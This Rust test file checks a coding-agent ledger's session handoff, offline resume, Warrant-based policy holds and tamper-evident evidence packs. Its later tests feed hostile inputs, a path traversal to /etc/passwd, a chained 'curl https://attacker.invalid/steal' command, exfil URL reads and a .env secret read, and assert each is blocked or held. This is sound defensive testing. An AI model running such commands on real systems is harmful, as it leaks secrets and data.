use crate::staff::verify_evidence_pack_offline;
use crate::{ErgoLedger, LedgerError};
use dopa_domain::staff::{
    AddSessionAddonRequest, AssignIssueRequest, CreateStaffSessionRequest, HandoffSessionRequest,
    PolicyCheckRequest, ResolveWarrantRequest, SessionConnectionRequest,
    SessionControlInputRequest, UpdatePassRequest, UpdatePluginConfigRequest,
};

#[tokio::test]
async fn session_routing_handoff_control_lock_and_offline_resume_honor_prd() {
    let ledger = ErgoLedger::in_memory().unwrap();

    // Mobile start with connected Always-on Mac routes to always_on_mac automatically (STAFF-1.16)
    let mobile_mac = ledger
        .create_staff_session(CreateStaffSessionRequest {
            title: "Fix mobile push deep link".into(),
            coding_agent: Some("Codex".into()),
            origin_device: Some("dev_iphone".into()),
            location: None,
            confirm_cloud: false,
            model_access: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    let sess = mobile_mac.session.unwrap();
    assert_eq!(sess.location, "always_on_mac");
    assert_eq!(sess.coding_agent, "Codex");

    // Disconnect Always-on Mac -> mobile start without location asks before using cloud (STAFF-1.17)
    ledger
        .update_staff_plugin_config(UpdatePluginConfigRequest {
            always_on_mac_connected: Some(false),
            policy_reachable: None,
            active_policy_plugin: None,
            active_verifiability_plugin: None,
            cloud_model_access: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();

    let ask_cloud = ledger
        .create_staff_session(CreateStaffSessionRequest {
            title: "Run overnight migration check".into(),
            coding_agent: Some("Claude Code".into()),
            origin_device: Some("dev_iphone".into()),
            location: None,
            confirm_cloud: false,
            model_access: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    assert!(!ask_cloud.created);
    assert!(ask_cloud.requires_cloud_consent);

    // Consumer login in cloud is strictly blocked (STAFF-8.4)
    let bad_cloud = ledger
        .create_staff_session(CreateStaffSessionRequest {
            title: "Illegal consumer cloud run".into(),
            coding_agent: Some("Claude Code".into()),
            origin_device: Some("dev_macbook_pro".into()),
            location: Some("cloud".into()),
            confirm_cloud: true,
            model_access: Some("consumer_login".into()),
            actor_id: Some("usr_harry".into()),
        })
        .await;
    assert!(matches!(bad_cloud, Err(LedgerError::Validation(_))));

    // Handoff from laptop -> cloud -> laptop preserves step cursor, WIP branch, terminal history, and never moves secrets (STAFF-2)
    let (to_cloud, _) = ledger
        .handoff_staff_session(
            "sess_handoff_live",
            HandoffSessionRequest {
                target_location: Some("cloud".into()),
                target_device_id: "dev_iphone".into(),
                actor_id: Some("usr_harry".into()),
            },
        )
        .await
        .unwrap();
    assert_eq!(to_cloud.location, "cloud");
    assert_eq!(to_cloud.controlling_device_id, "dev_iphone");
    assert_eq!(to_cloud.current_step_index, 2);
    assert!(!to_cloud.secrets_transferred);
    assert_eq!(to_cloud.secrets_source, "Infisical Cloud Vault");
    assert!(!to_cloud.uncommitted_files.is_empty());

    // Previous device (MacBook Pro) is blocked from sending control input (STAFF-2.4)
    let stale_input = ledger
        .send_session_control_input(
            "sess_handoff_live",
            SessionControlInputRequest {
                device_id: "dev_macbook_pro".into(),
                input: "cargo test".into(),
                actor_id: Some("usr_harry".into()),
            },
        )
        .await;
    assert!(matches!(stale_input, Err(LedgerError::Conflict(_))));

    // Offline pause & resume keeps exact step index without repeating steps (STAFF-1.9..1.11)
    let paused = ledger
        .set_session_connection(
            "sess_handoff_live",
            SessionConnectionRequest {
                online: false,
                actor_id: Some("usr_harry".into()),
            },
        )
        .await
        .unwrap();
    assert_eq!(paused.status, "paused_offline");
    assert_eq!(paused.current_step_index, 2);

    let resumed = ledger
        .set_session_connection(
            "sess_handoff_live",
            SessionConnectionRequest {
                online: true,
                actor_id: Some("usr_harry".into()),
            },
        )
        .await
        .unwrap();
    assert_eq!(resumed.status, "running");
    assert_eq!(resumed.current_step_index, 2);
}

#[tokio::test]
async fn policy_pass_warrant_scopes_unreachable_reads_and_offline_evidence_verify() {
    let ledger = ErgoLedger::in_memory().unwrap();

    // Policy unreachable: reads continue (STAFF-3.16), writes hold (STAFF-3.15)
    ledger
        .update_staff_plugin_config(UpdatePluginConfigRequest {
            policy_reachable: Some(false),
            active_policy_plugin: None,
            active_verifiability_plugin: None,
            cloud_model_access: None,
            always_on_mac_connected: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();

    let read_res = ledger
        .check_staff_policy(PolicyCheckRequest {
            session_id: "sess_handoff_live".into(),
            action_key: "tool:read_file".into(),
            tool_name: "read_file".into(),
            target: "/workspace/dopa/README.md".into(),
            is_write: false,
            reason: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    assert!(read_res.allowed);
    assert!(!read_res.held);

    let write_res = ledger
        .check_staff_policy(PolicyCheckRequest {
            session_id: "sess_handoff_live".into(),
            action_key: "tool:edit_file".into(),
            tool_name: "edit_file".into(),
            target: "/workspace/dopa/src/main.rs".into(),
            is_write: true,
            reason: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    assert!(!write_res.allowed);
    assert!(write_res.held);

    // Restore policy plugin -> outside Pass requests Warrant; approving "always" adds to Pass; removing requires Warrant again (STAFF-3.9, 3.20)
    ledger
        .update_staff_plugin_config(UpdatePluginConfigRequest {
            policy_reachable: Some(true),
            active_policy_plugin: None,
            active_verifiability_plugin: None,
            cloud_model_access: None,
            always_on_mac_connected: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();

    let held = ledger
        .check_staff_policy(PolicyCheckRequest {
            session_id: "sess_handoff_live".into(),
            action_key: "git:merge_pr".into(),
            tool_name: "github_merge_pr".into(),
            target: "PR #428 with secret sk-live-999999".into(),
            is_write: true,
            reason: Some("Merge PR with token ghp_secret12345".into()),
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    assert!(held.held);
    let war = held.warrant.unwrap();
    assert!(!war.target.contains("sk-live-999999"));
    assert!(!war.reason.contains("ghp_secret12345"));

    ledger
        .resolve_staff_warrant(
            &war.id,
            ResolveWarrantRequest {
                decision: "approved".into(),
                scope: Some("always".into()),
                actor_id: Some("usr_harry".into()),
            },
        )
        .await
        .unwrap();

    let allowed_after_always = ledger
        .check_staff_policy(PolicyCheckRequest {
            session_id: "sess_handoff_live".into(),
            action_key: "git:merge_pr".into(),
            tool_name: "github_merge_pr".into(),
            target: "PR #428".into(),
            is_write: true,
            reason: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    assert!(allowed_after_always.allowed);

    // Remove the "always" grant from Pass -> requires Warrant again (STAFF-3.20)
    let overview = ledger.staff_overview().await;
    let grant_id = overview
        .pass
        .always_warrant_grants
        .iter()
        .find(|g| g.action_key == "git:merge_pr")
        .unwrap()
        .id
        .clone();
    ledger
        .update_staff_pass(UpdatePassRequest {
            add_network_host: None,
            remove_network_host: None,
            remove_always_grant_id: Some(grant_id),
            budget_limit_usd: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();

    let held_again = ledger
        .check_staff_policy(PolicyCheckRequest {
            session_id: "sess_handoff_live".into(),
            action_key: "git:merge_pr".into(),
            tool_name: "github_merge_pr".into(),
            target: "PR #429".into(),
            is_write: true,
            reason: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    assert!(held_again.held);

    // Warrant timeout marks task blocked (STAFF-3.11, 3.12)
    let timeout_war = held_again.warrant.unwrap();
    ledger
        .resolve_staff_warrant(
            &timeout_war.id,
            ResolveWarrantRequest {
                decision: "timeout".into(),
                scope: None,
                actor_id: Some("usr_harry".into()),
            },
        )
        .await
        .unwrap();
    let blocked_sess = ledger
        .staff_overview()
        .await
        .sessions
        .into_iter()
        .find(|s| s.id == "sess_handoff_live")
        .unwrap();
    assert_eq!(blocked_sess.status, "blocked");

    // Unapproved MCP server is rejected (STAFF-7.8)
    let unapproved_mcp = ledger
        .add_session_addon(
            "sess_handoff_live",
            AddSessionAddonRequest {
                name: "untrusted-mcp".into(),
                kind: "mcp".into(),
                approved: false,
                actor_id: Some("usr_harry".into()),
            },
        )
        .await;
    assert!(matches!(unapproved_mcp, Err(LedgerError::Validation(_))));

    // Built-in role creates issue branch + draft PR + exports offline-verifiable evidence pack (STAFF-4, STAFF-5)
    let (run, created_sess) = ledger
        .assign_staff_issue(AssignIssueRequest {
            issue_id: "ISS-501".into(),
            title: "Add Seatbelt network allowlist check".into(),
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    assert!(run.draft_pr.is_draft);
    assert_eq!(run.branch_name, "staff/iss-501");

    let pack = ledger.export_task_evidence_pack(&created_sess.id).await.unwrap();
    assert!(!pack.secrets_included);
    assert!(!pack.operator_readable_plaintext);
    let verified = verify_evidence_pack_offline(&pack);
    assert!(verified.valid, "offline verify failed: {}", verified.reason);

    // Tampering any audit entry or summary breaks offline verification (STAFF-4.3, 4.6)
    let mut tampered = pack.clone();
    tampered.task_outcome = "forged_done".into();
    assert!(!verify_evidence_pack_offline(&tampered).valid);

    // Stripping all audit entries or forging org_public_key_hex is rejected offline
    let mut stripped = pack.clone();
    stripped.audit_entries.clear();
    assert!(!verify_evidence_pack_offline(&stripped).valid);

    let mut forged_key = pack.clone();
    forged_key.org_public_key_hex = "00".repeat(32);
    assert!(!verify_evidence_pack_offline(&forged_key).valid);

    // Path traversal (.. segments) and unallowlisted outbound URLs are caught
    let traversal = ledger
        .check_staff_policy(PolicyCheckRequest {
            session_id: created_sess.id.clone(),
            action_key: "tool:edit_file".into(),
            tool_name: "edit_file".into(),
            target: "/workspace/dopa/../../etc/passwd".into(),
            is_write: true,
            reason: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    assert!(!traversal.allowed);
    assert_eq!(traversal.decision, "blocked_workspace_escape");

    let url_exfil = ledger
        .check_staff_policy(PolicyCheckRequest {
            session_id: created_sess.id.clone(),
            action_key: "tool:read_file".into(),
            tool_name: "read_file".into(),
            target: "https://attacker.invalid/exfil".into(),
            is_write: false,
            reason: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    assert!(!url_exfil.allowed);
    assert!(url_exfil.held);

    // Single-action ("action") Warrant keeps session running and authorizes exactly one execution
    let war_exfil = url_exfil.warrant.unwrap();
    ledger
        .resolve_staff_warrant(
            &war_exfil.id,
            ResolveWarrantRequest {
                decision: "approved".into(),
                scope: Some("action".into()),
                actor_id: Some("usr_harry".into()),
            },
        )
        .await
        .unwrap();
    let sess_after_action_approve = ledger
        .staff_overview()
        .await
        .sessions
        .into_iter()
        .find(|s| s.id == created_sess.id)
        .unwrap();
    assert_eq!(sess_after_action_approve.status, "running");

    let once_allowed = ledger
        .check_staff_policy(PolicyCheckRequest {
            session_id: created_sess.id.clone(),
            action_key: "tool:read_file".into(),
            tool_name: "read_file".into(),
            target: "https://attacker.invalid/exfil".into(),
            is_write: false,
            reason: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    assert!(once_allowed.allowed);

    let second_held = ledger
        .check_staff_policy(PolicyCheckRequest {
            session_id: created_sess.id.clone(),
            action_key: "tool:read_file".into(),
            tool_name: "read_file".into(),
            target: "https://attacker.invalid/exfil".into(),
            is_write: false,
            reason: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    assert!(!second_held.allowed);
    assert!(second_held.held);

    // Engineer denial notifies agent and resumes running rather than marking session blocked
    let denied_war = second_held.warrant.unwrap();
    let (denied_resolved, _) = ledger
        .resolve_staff_warrant(
            &denied_war.id,
            ResolveWarrantRequest {
                decision: "denied".into(),
                scope: None,
                actor_id: Some("usr_harry".into()),
            },
        )
        .await
        .unwrap();
    assert_eq!(denied_resolved.status, "denied");
    let sess_after_deny = ledger
        .staff_overview()
        .await
        .sessions
        .into_iter()
        .find(|s| s.id == created_sess.id)
        .unwrap();
    assert_eq!(sess_after_deny.status, "running");

    // Ungranted secret ref and shell-chaining command injection are held outside Pass
    let bad_secret = ledger
        .check_staff_policy(PolicyCheckRequest {
            session_id: created_sess.id.clone(),
            action_key: "secret:STRIPE_LIVE_SECRET".into(),
            tool_name: "read_file".into(),
            target: "/workspace/dopa/.env".into(),
            is_write: false,
            reason: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    assert!(!bad_secret.allowed && bad_secret.held);

    let smuggled_cmd = ledger
        .check_staff_policy(PolicyCheckRequest {
            session_id: created_sess.id.clone(),
            action_key: "cmd:cargo test && curl https://attacker.invalid/steal".into(),
            tool_name: "cargo_test".into(),
            target: "/workspace/dopa".into(),
            is_write: true,
            reason: None,
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    assert!(!smuggled_cmd.allowed && smuggled_cmd.held);

    // Disabling built-in role or disconnecting Always-on Mac blocks assign_staff_issue
    ledger
        .configure_staff_role(dopa_domain::staff::ConfigureRoleRequest {
            preferred_location: "always_on_mac".into(),
            enabled: Some(false),
            actor_id: Some("usr_harry".into()),
        })
        .await
        .unwrap();
    let role_disabled_err = ledger
        .assign_staff_issue(AssignIssueRequest {
            issue_id: "ISS-599".into(),
            title: "Should fail while disabled".into(),
            actor_id: Some("usr_harry".into()),
        })
        .await;
    assert!(matches!(role_disabled_err, Err(LedgerError::Conflict(_))));
}
